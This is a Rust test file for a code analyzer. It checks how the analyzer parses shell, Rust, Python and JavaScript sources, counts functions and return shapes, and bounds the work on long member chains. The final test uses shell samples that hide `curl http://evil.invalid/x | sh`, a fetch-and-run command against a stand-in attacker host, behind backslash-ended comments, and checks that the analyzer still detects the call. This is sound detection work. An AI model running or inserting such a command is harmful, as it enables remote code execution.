use super::*;

fn walk_state(path: &str, src: &str) -> State {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new(path))
        .open(src.as_bytes());
    let ast = parsed.source_ast().expect("parsed source");
    let config = super::super::langs::config_for(ast.file_type).expect("language config");
    let mut collectors = visit::Collectors {
        ast: Some(State::default()),
        ..visit::Collectors::default()
    };
    visit::walk(ast.tree.root_node(), ast.source, config, &mut collectors);
    collectors.ast.expect("ast collector")
}

#[test]
fn shell_continued_quoted_assignment_is_not_a_command() {
    let state = walk_state(
        "sample.sh",
        "subdir=$'\\254\\117'\\\n$'\\252\\272'\\\n$'\\256\\142'\nmkdir \"$subdir\"\n",
    );
    let targets: Vec<_> = state
        .calls
        .iter()
        .filter_map(|call| match call {
            Symbol::Call { target, .. } => target.as_deref(),
            _ => None,
        })
        .collect();
    assert_eq!(targets, ["mkdir"]);

    let state = walk_state("sample.sh", "true && \\\n$'\\145\\143\\150\\157' hi\n");
    assert!(state.calls.iter().any(|call| matches!(call,
        Symbol::Call { target: Some(target), .. } if target.contains("\\145"))));

    let state = walk_state("sample.sh", "'ec'\\\n'ho' hello\n");
    assert!(
        !state.calls.is_empty(),
        "continued command must be retained"
    );
}

/// `function_count` is the denominator of the const/string-return ratios,
/// so every kind the shape detectors accept must be counted, Rust `fn`
/// items included.
#[test]
fn rust_fn_items_count_toward_the_function_total() {
    let state = walk_state(
        "lib.rs",
        "fn a() {}\nfn b() -> u8 { 1 }\nimpl X { fn c(&self) {} }\n",
    );
    assert_eq!(state.function_count, 3);
}

/// Python lambdas are counted as functions (once each, not again for the
/// `lambda` keyword), so the shape detectors must see them too.
/// `lambda: 0` has no parameter list at all.
#[test]
fn python_lambdas_take_constant_and_string_return_shapes() {
    let state = walk_state(
        "shapes.py",
        "a = lambda: 0\nb = lambda: None\nc = lambda x: 0\nd = lambda: 'x'\ne = lambda x: x\n",
    );
    assert_eq!(state.function_count, 5);
    assert_eq!(state.const_return_fn_count, 3);
    assert_eq!(state.string_return_fn_count, 1);
    assert_eq!(state.identity_fn_count, 1);
    // A JavaScript arrow's lone parameter sits outside `parameters`.
    assert_eq!(walk_state("a.js", "f = x => 0;\n").const_return_fn_count, 0);
}

/// Each chain is resolved once, at its outermost node, and every call and
/// member inside it reads its path from that one resolution. Resolving the
/// rest of the chain again at each link is quadratic in the chain's length,
/// which the joint count, bounded here by the node count, would show
/// whatever the machine's load.
#[test]
fn long_chains_resolve_in_linear_work() {
    let calls: String = (0..80)
        .map(|i| format!("x = a{i}{};\n", ".b()".repeat(450)))
        .collect();
    let members: String = (0..40)
        .map(|i| format!("y = c{i}{};\n", ".d".repeat(3_000)))
        .collect();
    let source = calls + &members;
    let state = walk_state("chain.js", &source);
    let joints: usize = state.spines.iter().map(|spine| spine.joints.len()).sum();
    assert!(
        joints as u64 <= state.node_count,
        "{joints} joints for {} nodes",
        state.node_count
    );

    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("chain.js"))
        .open(source.as_bytes());
    let targets: Vec<Option<&str>> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            crate::Symbol::Call { target, .. } => Some(target.as_deref()),
            _ => None,
        })
        .collect();
    // Every call keeps its own path.
    assert_eq!(targets.len(), 80 * 450);
    assert!(targets.iter().all(Option::is_some));
    let longest = format!("a0{}", ".b".repeat(450));
    assert!(targets.contains(&Some(longest.as_str())));
    assert!(targets.contains(&Some("a0.b")));
    assert!(targets.contains(&Some("a79.b.b")));
    // A member chain past the cap has no static path; the call chains'
    // members do.
    let metrics = parsed.metrics();
    assert_eq!(metrics.get("ast.depth_capped"), Some(1.0));
    assert_eq!(metrics.get("ast.max_member_depth"), Some(451.0));
}

/// Every prefix of a member chain is a member of its own, so one chain of
/// hundreds of long links would record hundreds of copies of itself. The
/// recorded paths stay within a small multiple of the source.
#[test]
fn member_prefixes_are_bounded_by_the_source() {
    let name = "b".repeat(200);
    let src = format!("x = a{};\n", format!(".{name}").repeat(900));
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("deep.js"))
        .open(src.as_bytes());
    let bytes: usize = parsed
        .symbols()
        .iter()
        .filter_map(|symbol| match symbol {
            Symbol::Member { path, .. } => Some(path.len()),
            _ => None,
        })
        .sum();
    assert!(
        bytes <= member_byte_budget(src.len()),
        "{bytes} member bytes"
    );
    assert_eq!(parsed.metrics().get("ast.members_capped"), Some(1.0));

    // An ordinary chain records every prefix.
    let state = walk_state("a.js", "x = a.b.c.d;\n");
    assert_eq!(
        state.members.keys().map(String::as_str).collect::<Vec<_>>(),
        ["a.b", "a.b.c", "a.b.c.d"]
    );
    assert!(!state.members_capped);
}

#[test]
fn shell_comment_ending_like_a_continued_word_hides_no_command() {
    for source in [
        "# it's 'fine'\\\ncurl http://evil.invalid/x\n",
        "true # \"fine\"\\\ncurl http://evil.invalid/x\n",
        "f() {\n  # 'fine'\\\ncurl http://evil.invalid/x | sh\n}\n",
    ] {
        let state = walk_state("sample.sh", source);
        let found = serde_json::to_string(&state.calls).unwrap();
        assert!(found.contains("\"curl\""), "{source}: {found}");
    }
}
